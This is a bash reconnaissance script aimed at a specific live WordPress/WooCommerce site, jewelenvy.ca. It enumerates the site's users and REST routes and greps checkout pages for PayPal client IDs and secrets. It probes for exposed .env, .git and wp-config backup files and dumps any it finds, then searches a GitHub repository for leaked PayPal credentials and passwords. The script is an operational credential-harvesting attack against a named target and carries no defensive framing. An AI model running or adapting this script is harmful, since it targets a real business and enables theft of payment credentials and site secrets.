#!/bin/bash
set -x
exec >out.log 2>&1
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124 Safari/537.36'
B=https://www.jewelenvy.ca
get(){ echo "### $1"; curl -sS -k -L -m 25 -A "$UA" "$1" 2>&1; echo; echo "----END----"; }
echo "=========== WP REST ROUTES ==========="
curl -sS -k -m 25 -A "$UA" "$B/wp-json/" -o wpjson.txt 2>&1
grep -oE '"/(wc|wp|paypal|ppcp|tribe|anspress)[^"]*"' wpjson.txt | sort -u | head -120
echo "=========== USERS ==========="
curl -sS -k -L -m 20 -A "$UA" "$B/wp-json/wp/v2/users?per_page=100" -o users.txt 2>&1; head -c 3000 users.txt; echo
echo "=========== WC STORE ==========="
curl -sS -k -m 20 -A "$UA" "$B/wp-json/wc/store/v1/cart" 2>&1 | head -c 1500; echo
echo "=========== PAGES/CHECKOUT GREP ==========="
for p in "" "shop/" "cart/" "checkout/" "register-online/" "my-account/"; do
  f="pg_$(echo $p|tr '/' '_').html"
  curl -sS -k -L -m 25 -A "$UA" "$B/$p" -o "$f" 2>/dev/null
  echo "--- /$p size=$(wc -c <"$f" 2>/dev/null)"
  grep -oiE 'client-id=[A-Za-z0-9_-]+|client_id["'"'"']?[:=]["'"'"']?[A-Za-z0-9_-]{8,}|client_secret["'"'"']?[:=]["'"'"']?[A-Za-z0-9_-]{8,}|APP-[A-Z0-9]{12,}|"A22[A-Z0-9]+"|[A-Za-z0-9-]+\.jewelenvy\.ca|paypal[a-z/_.-]*\.js|ppcp|woocommerce-paypal' "$f" 2>/dev/null | sort -u | head -40
done
echo "=========== BACKUP / CONFIG FILES ==========="
for p in .env .env.local .env.production .git/config .git/HEAD wp-config.php.bak wp-config.php.save wp-config.php.old wp-config.php.txt wp-config.php~ wp-config.bak wp-config.txt .wp-config.php.swp wp-config.php.swp wp-config.original debug.log wp-content/debug.log wp-content/uploads/ wp-content/plugins/ readme.html license.txt xmlrpc.php wp-config.php .htaccess; do
  code=$(curl -sS -k -m 20 -A "$UA" -o "bk" -w '%{http_code} %{size_download}' "$B/$p" 2>&1)
  echo "--- $p => $code"; 
  if [ "${code%% *}" = "200" ] && [ "${code##* }" -gt 0 ]; then head -c 700 bk; echo; fi
done
echo "=========== EVENTOMATIC REPO TREE ==========="
curl -sS -m 25 -H "Authorization: Bearer $GH_TOKEN" "https://api.github.com/repos/Lornestar/Eventomatic/git/trees/HEAD?recursive=1" 2>&1 | grep -oE '"path": *"[^"]+"' | head -120
echo "=========== EVENTOMATIC SEARCH APP-/paypal ==========="
curl -sS -m 25 -H "Authorization: Bearer $GH_TOKEN" "https://api.github.com/repos/Lornestar/Eventomatic/git/trees/HEAD?recursive=1" -o tree.txt
for f in $(grep -oE '"path": *"[^"]+\.(php|js|json|env|txt|md|config|inc)"' tree.txt | sed 's/.*"path": *"//;s/"$//' | head -60); do
  case "$f" in *.php|*.js|*.json|*.env|*.txt|*.inc|*.config|*.md)
    c=$(curl -sS -m 20 "https://raw.githubusercontent.com/Lornestar/Eventomatic/HEAD/$f" 2>/dev/null)
    if echo "$c" | grep -qiE 'paypal|client_secret|client_id|APP-|api1\.jewelenvy|A22THS|signature'; then
      echo "==== FILE $f"; echo "$c" | grep -inE 'paypal|client_secret|client_id|APP-|api1\.jewelenvy|A22THS|signature|password|secret' | head -20
    fi;; esac
done
echo "end $(date -u)"
